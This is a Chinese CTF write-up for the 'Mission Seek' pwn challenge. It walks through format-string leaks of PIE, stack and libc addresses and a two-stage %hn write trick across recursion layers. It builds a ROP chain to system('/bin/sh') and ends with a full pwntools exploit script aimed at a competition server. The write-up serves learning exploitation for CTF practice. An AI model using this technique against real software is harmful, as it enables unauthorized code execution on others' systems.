---
title: "Mission Seek｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week2，Mission Seek 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week2"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 7
challenge: "Mission Seek"
discipline: "Pwn"
week: "Week2"
ShowToc: true
ShowPostNavLinks: true
---

查保护，保护开的很严，要么是mprotect改权限，要么有fmt任意写，保护多的情况下大多如此。

![Mission Seek 解题截图 1](7abb593e2d4fe0c84e08af39ec0d4dea.png)

两个关键函数enter与leave的伪代码，很显然有fmt，思考方向就是顺着fmt读取的那个地址看下去

![Mission Seek 解题截图 2](c22bff1ef8c0e8aefd17d0cdc099abf8.png)

![Mission Seek 解题截图 3](a5e0183c322d93576c7fe85e4a9bf0c2.png)

嗯我看看，a1是给它的参数，那就按下X找是谁调用它：

![Mission Seek 解题截图 4](39b5dbc14b822852cf151df65fba602d.png)

我怎么看到free了，非栈fmt是吧，GOT表因为保护已经不可写了，指针嵌套就行，不过我还是翻译一下我截的图中看出的东西串起来是什么：a1 指向栈 →a1 + 16定位到「存 ptr 的栈槽」→ *取出堆地址 → printf 读堆 = 输入。有fmt了肯定要好好读一次，数字不连贯是跳过了不可读的东西：

```python
%6$ 0xa0000000000000a   %7$ 0x7ffee6a45640   %9$ 0x8f883e1a74a46200
%10$ 0x7ffee6a45690     %11$ 0x7714df169584  %16$ 0x7ffee6a45668
%18$ 0x55556bd022a0     %20$ 0x5345454b52454300  %25$ 0x8f883e1a74a46200
%26$ 0x7ffee6a456b0     %27$ 0x7714df169673  %31$ 0x7714dee2a1ca
%35$ 0x7714df16962a
```

根据页对齐：

%11$ − 0x1584 = 0x7714df168000
%27$ − 0x1673 = 0x7714df168000
%35$ − 0x162a = 0x7714df168000

这三个数减去IDA中获取的偏移是同一个基址也就是PIE基址，35是main函数地址，，那么31就是其返回地址，这个减去libc中main的返回地址偏移就是libc基址，余下的数据是这么判断的：

%7$  = 0x7ffee6a45640 = &v4 = v4[0] 槽地址
%16$ = 0x7ffee6a45668 = &s_ = v4[0] 里存的值,后面我用self表示
%7$ + 0x28 = 0x7ffee6a45668 = %16$（s_ 在 &v4+0x28）

enter与leave不碰v4[0]与v4[1]，所以 self / parent 两个栈槽是可以随便篡改不破坏程序逻辑，是天生的写的跳板

因为glibc printf_positional会预先快照所有 %N$参数值，所以同一次 printf 内先 %7$hn改了 self，后面%16$读到的仍是旧self，写进去无害），而echo_enter与echo_leave复用同一个 buf、各自是一次独立 printf：

```python
payload = %<low2>c %7$hn %<delta>c %16$hn

ENTER（本层首次 printf）：
  %7$hn  把 self 低 2 字节改成 target&0xffff（铺路：self 现在指向目标）
  %16$hn 读到【旧 self】= &s_ → 写进 s_ buffer（无害）

LEAVE（复用同一 buf 的第二次 printf）：
  %7$hn  再写一次同样 low2
  %16$hn 这次读到【ENTER 改过的新 self】= target → 真正落笔写目标
```

也就是说，一层能写2字节

现在路已经很显然了：

explore 栈帧 sub rsp,0x70，递归传 lea rax,[rbp-0x50]：

- 每层调用开销：push rbp + sub rsp,0x70 + call 压返回地址 = 0x80
- 所以每层 explore_rbp 相差 0x80
- 各层 echo_enter 栈帧结构完全相同 → 各层 %N$ 槽号完全相同
- v4[0]在父层栈帧，子层栈更低，不会覆盖父层被改的 self

一路选d深入（每层 ENTER 铺路），到最深层选 r，返回时逐层 LEAVE 改值。最后 layer0 的ret触发 ROP

ROP逻辑：

返回地址 ret = explore_rbp + 8
ret+0x00 = pop rdi; pop rbp; ret   (libc+0x2a873)
ret+0x08 = "/bin/sh"
ret+0x10 = 正好是 explore canary 槽，被 pop rbp 弹掉，免写
ret+0x18 = system

PIE / libc 都是48位地址，高 2 字节恒 0；返回地址槽及其后原值高 2 字节也是0，所以每个 qword 只覆盖低 6 字节也就是3次%hn

exp:

```python
from pwn import *
context(arch = 'amd64' , os = 'Linux')
libc = ELF('./libc.so.6')
io = remote('nc1.ctfplus.cn', 49544)

# 参数位置(按栈布局数出来的固定值)
CHAIN = 7
WRITE = 16
SELF = 16
LIBC_SLOT = 31

# libc 里 main 的返回地址偏移:
main_ret_off = next(libc.search(asm('call rax; mov edi, eax; call $+5')[:5])) + 2
pop_rdi_rbp = ROP(libc).find_gadget(['pop rdi', 'pop rbp', 'ret']).address
binsh = next(libc.search(b'/bin/sh\x00'))
system = libc.sym['system']

# 第一层:泄漏自身栈地址和 libc 返回地址
io.sendline(f'%{SELF}$p|%{LIBC_SLOT}$p'.encode())
io.recvuntil(b'--- stratum 0 ---\n')
blob = io.recvuntil(b'\n<<SEEK::ENTER::END>>', drop = True)
self0, libc_ret = [int(t, 16) for t in blob.split(b'|')]
libc_base = libc_ret - main_ret_off

# 返回地址槽 = 泄漏的自身地址 + 0x28 + 8
ret_addr = self0 + 0x28 + 8
rop = [(0x00, libc_base + pop_rdi_rbp), (0x08, libc_base + binsh), (0x18, libc_base + system)]
writes = [(off + 2 * k, (val >> (16 * k)) & 0xffff) for off, val in rop for k in range(3)]

# 每个 2 字节用格式串写:
for off, word in writes:
    io.recvuntil(b'> ')
    io.sendline(b'd')
    low2 = (ret_addr + off) & 0xffff
    delta = (word - low2) & 0xffff
    io.sendline(f'%{low2}c%{CHAIN}$hn%{delta}c%{WRITE}$hn'.encode())

io.recvuntil(b'> ')
io.sendline(b'r')
io.interactive()
```
